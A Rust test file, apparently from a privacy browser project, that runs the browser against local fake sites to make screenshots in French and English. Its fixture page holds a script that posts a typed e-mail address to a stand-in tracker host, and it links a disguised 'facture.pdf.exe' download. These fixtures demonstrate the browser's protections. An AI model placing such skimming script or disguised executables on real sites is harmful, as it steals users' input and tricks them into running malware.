//! Real pictures of the program for the page that presents the project. They prove nothing, and are only made when asked for:
//! `BRUME_PICTURES` names their folder.

use std::{env, fs, path::Path, thread, time::Duration};

use serde_json::json;

use crate::{
    harness::{Browser, profile::Profile, wait_until},
    proxy::Proxy,
    sealed::type_in,
    server::{Answer::*, Site},
};

const ACCOUNT: &str = "<!doctype html><meta charset=utf-8><title>TITLE</title><style>
body { font: 17px system-ui; margin: 0; padding: 34px 0; background: #fff; color: #0a0b12; }
main { width: 320px; margin: auto; } h1 { font-size: 28px; margin: 0 0 20px; } label { font-size: 14px; }
input { box-sizing: border-box; width: 100%; font: inherit; padding: 9px; margin: 6px 0 14px; border: 2px solid #1f3df0; }
button { width: 100%; font: inherit; padding: 10px; border: 0; background: #0a0b12; color: #fff; }
</style><main><h1>TITLE</h1><label>E-mail<input id=field type=email></label><button>SEND</button></main><script>
field.oninput = () => field.value.length > 9 && fetch('http://pisteur.example:' + (location.port || 80), { method: 'POST', mode: 'no-cors', body: field.value });
</script>";

const INVOICE: &str = "<!doctype html><title>Facture</title><style>body { background: #fff }</style><a id=file href='/facture.pdf.exe'>x</a>";

fn save(browser: &Browser, folder: &Path, name: &str) {
    // The end of what moves in the interface.
    thread::sleep(Duration::from_secs(2));
    fs::write(folder.join(format!("{name}.bmp")), browser.picture()).unwrap();
}

#[test]
#[ignore = "only makes pictures"]
fn the_program_as_it_is() {
    let folder = env::var_os("BRUME_PICTURES").expect("the folder of the pictures");
    let folder = Path::new(&folder);
    fs::create_dir_all(folder).unwrap();
    for (language, title, send) in [
        ("french", "Crée ton compte", "Envoyer"),
        ("english", "Create your account", "Send"),
    ] {
        let account = ACCOUNT.replace("TITLE", title).replace("SEND", send);
        let site = Site::start(&[
            ("/compte", Page(account.leak())),
            ("/facture", Page(INVOICE)),
            ("/facture.pdf.exe", File),
        ]);
        let sites = ["boutique.example", "facture.example", "pisteur.example"];
        let settings = json!({ "language": language, "theme": "light", "httpSites": sites });
        let profile = Profile::new("", settings);
        // The proxy leads these names to this computer.
        let proxy = Proxy::start(&sites.map(|name| (name, 80, site.address())));
        let port = &proxy.settings()["proxyPort"];
        let engine = format!("--proxy-server=socks5://127.0.0.1:{port}");
        let browser = profile.start_with(&["--scale", "2", "--engine-options", &engine]);

        let url = |host: &str, path: &str| format!("http://{host}{path}");
        let view = browser.open(&url("boutique.example", "/compte"));
        type_in(&view, "#field", "lea@exemple.fr");
        browser.until("S.page.sealed.length");
        save(&browser, folder, &format!("{language}-sealed"));

        browser
            .open(&url("facture.example", "/facture"))
            .click("#file");
        browser.until("S.downloads[0]?.inspection?.state === 'done'");
        save(&browser, folder, &format!("{language}-file"));
        browser.run("downloads");
        save(&browser, folder, &format!("{language}-file-again"));
        browser.send(
            "download",
            json!({ "id": browser.get("S.downloads[0].id"), "action": "delete" }),
        );
        browser.kill();

        // The real lists, from the sites that make them.
        let browser = profile.start_with(&["--scale", "2"]);
        browser.send("update-filters", json!(null));
        wait_until("the filter lists", || {
            browser.get("S.blocker.filters > 1000 && !S.blocker.updating") == json!(true)
        });
        browser.run("settings");
        browser
            .interface()
            .until("document.querySelectorAll('.home-card').length > 2");
        browser
            .interface()
            .eval("document.querySelectorAll('.home-card')[2].click(); 0");
        browser
            .interface()
            .until("document.querySelector('.guards')");
        save(&browser, folder, &format!("{language}-privacy"));
        browser.interface().eval(
            "document.querySelector('[data-part=\"forget\"]').scrollIntoView({ block: 'center' })",
        );
        save(&browser, folder, &format!("{language}-erased"));
        println!("filters: {}", browser.get("S.blocker.filters"));
        drop(site);
        // Nothing is left to prove, and the window may ask to stay or not.
        browser.kill();
    }
}
